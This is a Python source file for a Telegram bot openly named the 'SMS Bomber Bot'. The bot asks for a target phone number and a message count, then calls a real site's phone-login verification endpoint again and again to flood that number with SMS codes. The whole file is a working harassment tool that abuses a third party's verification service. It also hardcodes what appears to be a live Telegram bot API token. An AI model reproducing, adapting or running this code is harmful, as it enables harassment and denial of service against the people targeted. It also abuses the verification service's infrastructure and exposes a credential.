import requests
import telebot
from telebot import types

API_TOKEN = '7967640685:AAHhh-nf4LEmJCh-JeFfD80iUmHgodtGjaU'
bot = telebot.TeleBot(API_TOKEN)

@bot.message_handler(commands=['start'])
def start(message):
    bot.send_message(message.chat.id, "Welcome to the SMS Bomber Bot! Please enter the phone number you want to target:")
    bot.register_next_step_handler(message, get_phone_number)

def get_phone_number(message):
    phone_number = message.text
    bot.send_message(message.chat.id, f"You entered: {phone_number}. How many SMS messages do you want to send?")
    bot.register_next_step_handler(message, get_sms_count, phone_number)

def get_sms_count(message, phone_number):
    try:
        sms_count = int(message.text)
        bot.send_message(message.chat.id, f"Preparing to send {sms_count} SMS messages to {phone_number}.")
        start_attack(phone_number, sms_count, message.chat.id)
    except ValueError:
        bot.send_message(message.chat.id, "Please enter a valid number for SMS count.")
        bot.register_next_step_handler(message, get_sms_count, phone_number)

def start_attack(phone_number, sms_count, chat_id):
    for _ in range(sms_count):
        response = requests.get(f'https://bikroy.com/data/phone_number_login/verifications/phone_login?phone={phone_number}')
        if response.status_code == 200:
            bot.send_message(chat_id, f"SMS sent to {phone_number}.")
        else:
            bot.send_message(chat_id, f"Failed to send SMS to {phone_number}.")
            break

if __name__ == '__main__':
    bot.polling(none_stop=True)
